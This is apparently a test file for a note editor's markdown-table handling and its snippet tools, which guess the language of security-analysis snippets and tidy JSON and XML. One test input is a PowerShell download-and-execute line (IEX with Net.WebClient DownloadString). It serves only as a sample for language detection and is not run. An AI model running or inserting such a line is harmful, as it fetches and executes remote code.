// The parts of the editor that work on plain text.
import assert from 'node:assert/strict';
import test from 'node:test';
import { guess, tidy } from '../workspace/editor/snippets.js';
import { actions, blank, fromCells, tableAt, write } from '../workspace/editor/tables.js';

const source = 'Before\n\n|Time|Source \\| kind|\n|:-|-:|\n|10:24|a|\n| 9:10 | bbbb |\n\nAfter';
const at = (word) => tableAt(source, source.indexOf(word) + 1);

test('a table is found, read and written straight', () => {
  assert.equal(tableAt(source, 2), undefined);
  assert.equal(tableAt('a | b\nc | d', 2), undefined, 'two lines with a pipe are not a table');
  const t = at('bbbb');
  assert.deepEqual([t.row, t.col, t.align], [2, 1, ['left', 'right']]);
  const { text, spot } = write(t);
  assert.equal(text, '| Time  | Source \\| kind |\n| :---- | -------------: |\n| 10:24 |              a |\n| 9:10  |           bbbb |');
  assert.equal(text.slice(...spot(2, 1)), 'bbbb');
  assert.equal(write(tableAt(text, 3)).text, text, 'writing it again changes nothing');
  assert.equal(source.slice(t.from, t.to), source.split('\n').slice(2, 6).join('\n'));
});

test('tables inside a callout keep their place in it', () => {
  const t = tableAt('> [!note] A\n> | a | b |\n> | - | - |\n> | 1 | 2 |', 50);
  assert.deepEqual(t.rows, [['a', 'b'], ['1', '2']]);
  assert.ok(write(t).text.split('\n').every((l) => l.startsWith('> |')));
});

test('moving, adding, removing and sorting', () => {
  const t = blank(2, 1);
  for (let i = 0; i < 4; i++) actions.next(t);
  assert.deepEqual([t.row, t.col, t.rows.length], [2, 0, 3], 'Tab in the last cell adds a row');
  actions.addColumn(t);
  assert.deepEqual([t.col, t.align.length, t.rows.every((r) => r.length === 3)], [1, 3, true]);
  actions.removeColumn(t);
  actions.removeRow(t);
  assert.deepEqual([t.rows.length, t.align.length], [2, 2]);
  const s = at('Time');
  actions.sort(s);
  assert.deepEqual(s.rows.map((r) => r[0]), ['Time', '9:10', '10:24']);
  actions.sort(s);
  assert.deepEqual(s.rows.map((r) => r[0]), ['Time', '10:24', '9:10']);
  assert.equal(write(fromCells([['a|b', 'x\ny'], ['1']])).text, '| a\\|b | x y |\n| ---- | --- |\n| 1    |     |');
});

test('code is recognised', () => {
  for (const [language, text] of Object.entries({
    powershell: '$url = "http://x"; IEX (New-Object Net.WebClient).DownloadString($url)',
    python: 'import re\ndef a(b):\n  return 1', bash: 'grep -i failed /var/log/auth.log | wc -l', json: '{"a": 1}', yara: 'rule A { strings: $a = "x" condition: $a }',
    suricata: 'alert http $HOME_NET any -> any any (msg:"x"; sid:1;)', sigma: 'title: A\nlogsource:\n  product: windows\ndetection:\n  condition: x', xml: '<Event><Id>1</Id></Event>',
    kusto: 'SecurityEvent\n| where EventID == 4688', 'splunk-spl': 'index=main EventCode=1 | stats count by host', sql: 'SELECT a FROM b', reg: '[HKEY_LOCAL_MACHINE\\Software]', log: '2027-01-01 10:25:41 Accepted', text: 'Parent WINWORD.EXE',
  })) assert.equal(guess(text), language, text);
});

test('tidying changes only the space between things', () => {
  const big = '{"LogonId":12345678901234567890,"a":[],"b":[1.10,{"c":"x, {y}: \\"z\\""}],"ok":true}';
  const out = tidy.json(big);
  assert.match(out, /^\{\n  "LogonId": 12345678901234567890,\n  "a": \[\],\n  "b": \[\n    1\.10,/, 'long numbers keep every digit');
  assert.deepEqual(JSON.parse(out), JSON.parse(big));
  assert.equal(tidy.json('{"a":1}\n{"a":2}'), '{\n  "a": 1\n}\n{\n  "a": 2\n}');
  assert.equal(tidy.json('{"a":"{"}'), '{\n  "a": "{"\n}');
  assert.equal(tidy.json('{broken'), undefined);
  assert.equal(tidy.xml('<Event><System><Id>1</Id><Time a="b"/></System><Data Name="Image">C:\\a b.exe</Data><E></E></Event>'), '<Event>\n  <System>\n    <Id>1</Id>\n    <Time a="b"/>\n  </System>\n  <Data Name="Image">C:\\a b.exe</Data>\n  <E></E>\n</Event>');
});
